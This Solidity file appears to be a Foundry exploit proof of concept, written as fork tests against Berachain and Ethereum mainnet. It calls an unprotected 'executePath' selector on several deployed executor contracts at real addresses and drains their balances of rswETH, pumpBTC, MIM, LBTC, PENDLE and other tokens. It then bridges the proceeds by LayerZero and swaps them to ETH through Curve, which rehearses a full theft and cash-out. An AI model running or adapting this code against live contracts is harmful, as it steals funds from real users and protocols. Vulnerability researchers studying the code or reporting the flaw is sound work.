// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
    function assume(bool condition) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function withdraw(uint256) external;
}

struct SendParam {
    uint32 dstEid;
    bytes32 to;
    uint256 amountLD;
    uint256 minAmountLD;
    bytes extraOptions;
    bytes composeMsg;
    bytes oftCmd;
}
struct MessagingFee { uint256 nativeFee; uint256 lzTokenFee; }
interface IOFT {
    function quoteOFT(SendParam calldata p) external view returns (uint256,uint256,uint256,uint256,uint256,uint256,bytes[] memory,uint256,uint256);
    function quoteSend(SendParam calldata p, bool payInLzToken) external view returns (MessagingFee memory);
    function send(SendParam calldata p, MessagingFee calldata fee, address refundAddress) external payable returns (bytes32, uint64, MessagingFee memory);
}

interface ICurve {
    function get_dy(int128 i, int128 j, uint256 dx) external view returns (uint256);
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy, address receiver) external returns (uint256);
}

contract Ex224BeraForkTest {
    event log_named_uint(string key, uint256 val);
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 private constant FORK_BLOCK = 30789254;
    address constant RSWETH_EXEC = 0x062a2B0eeA575f659a1aaf18c1DF5D93E0528245;
    address constant RSWETH = 0x850CDF416668210ED0c36bfFF5d21921C7adA3b8;
    address constant PUMPBTC = 0x1fCca65fb6Ae3b2758b9b2B394CB227eAE404e1E;
    address constant MIM = 0x5B82028cfc477C4E7ddA7FF33d59A23FA7Be002a;
    address constant EUL = 0xEb9b5f4EB023aE754fF59A04c9C038D58606DAC6;
    address constant LBTC = 0xecAc9C5F704e954931349Da37F60E39f515c11c1;
    address constant PENDLE = 0xFf9c599D51C407A45D631c6e89cB047Efb88AeF6;
    address constant AIBERA = 0xCc6A16bcFda7D0ebE168F69Ef7b946e96A90E67F;

    function setUp() public {
        vm.createSelectFork(vm.envString("BERA_RPC"), FORK_BLOCK);
    }

    function _sweep(address executor, address token, address caller) internal returns (uint256 amt) {
        amt = IERC20(token).balanceOf(executor);
        require(amt > 0, "zero");
        uint256 beforeBal = IERC20(token).balanceOf(caller);
        (bool ok,) = executor.call(abi.encodeWithSelector(bytes4(0x3e9a2161), abi.encodePacked(token)));
        require(ok, "executePath failed");
        require(IERC20(token).balanceOf(caller) - beforeBal == amt, "not received");
        require(IERC20(token).balanceOf(executor) == 0, "not drained");
    }

    function testDrainAllMainAndExtraTokens() public {
        require(_sweep(RSWETH_EXEC, RSWETH, address(this)) == 25967953823087152, "rswETH amt");
        require(_sweep(0x12622Dae56eC7A25F6cfeB96DB88651c5BF7861d, PUMPBTC, address(this)) == 26245, "pumpA");
        require(_sweep(0x8430e3574EEb85b39B053B4022CfA27f951f48c7, PUMPBTC, address(this)) == 26204, "pumpB");
        require(_sweep(0x27F66bA3fDa600239F48526Bb26A1F8D5700ccf7, MIM, address(this)) == 2893086551059724048, "MIM");
        require(_sweep(0x27F66bA3fDa600239F48526Bb26A1F8D5700ccf7, EUL, address(this)) == 5955807349986802, "EUL");
        require(_sweep(0x415744995e9D35A00189C216c37546E9139F5C2c, LBTC, address(this)) == 56, "LBTC");
        require(_sweep(0x12622Dae56eC7A25F6cfeB96DB88651c5BF7861d, PENDLE, address(this)) == 364875276594563, "PENDLE");
        require(_sweep(0x27F66bA3fDa600239F48526Bb26A1F8D5700ccf7, AIBERA, address(this)) == 19932521003103308257762, "AIBERA");
        require(IERC20(PUMPBTC).balanceOf(address(this)) == 52449, "pump total");
    }

    function testOftQuoteAndSendRswETH() public {
        uint256 amt = _sweep(RSWETH_EXEC, RSWETH, address(this));
        bytes memory opts = hex"00030100110100000000000000000000000000030d40";
        SendParam memory p = SendParam({
            dstEid: 30101,
            to: bytes32(uint256(uint160(address(0xBEEF)))), // base prefix
            amountLD: amt,
            minAmountLD: (amt * 99) / 100,
            extraOptions: opts,
            composeMsg: "",
            oftCmd: ""
        });
        // call quoteSend as static call via low-level? direct interface
        MessagingFee memory fee = IOFT(RSWETH).quoteSend(p, false);
        emit log_named_uint("quoteSend nativeFee wei BERA", fee.nativeFee);
        emit log_named_uint("amountSentLD", 25967000000000000);
        require(fee.nativeFee > 0 && fee.lzTokenFee == 0, "bad fee");
        vm.deal(address(this), fee.nativeFee);
        require(address(this).balance >= fee.nativeFee, "fee balance");
        (bytes32 guid, uint64 nonce, MessagingFee memory paid) = IOFT(RSWETH).send{value: fee.nativeFee}(p, fee, address(this));
        require(guid != bytes32(0), "guid");
        require(paid.nativeFee == fee.nativeFee, "paid fee");
        require(IERC20(RSWETH).balanceOf(address(this)) == amt - 25967000000000000, "dust remains");
    }
}

contract Ex224EthExitForkTest {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 private constant FORK_BLOCK = 26740056;
    address constant RSWETH = 0xFAe103DC9cf190eD75350761e95403b7b8aFa6c0;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant ADAPTER = 0x1486D39646cdee84619bd05997319545A8575079;
    address constant CURVE = 0xeE04382c4cA6c450213923fE0f0daB19b0ff3939;

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_RPC"), FORK_BLOCK);
    }

    event log_named_uint(string key, uint256 val);
    receive() external payable {}
    function testCurveExitRswETHToETH() public {
        uint256 amt = 25967000000000000;
        require(IERC20(RSWETH).balanceOf(ADAPTER) >= amt, "adapter inventory");
        vm.prank(ADAPTER);
        require(IERC20(RSWETH).transfer(address(this), amt), "transfer");
        uint256 quoted = ICurve(CURVE).get_dy(1, 0, amt);
        IERC20(RSWETH).approve(CURVE, amt);
        uint256 ethBefore = address(this).balance;
        uint256 wethOut = ICurve(CURVE).exchange(1, 0, amt, (quoted * 995) / 1000, address(this));
        require(wethOut >= (quoted * 995) / 1000, "slippage");
        IWETH(WETH).withdraw(wethOut);
        require(address(this).balance - ethBefore == wethOut, "unwrap");
        emit log_named_uint("quotedWETH", quoted);
        emit log_named_uint("wethOut", wethOut);
    }
}
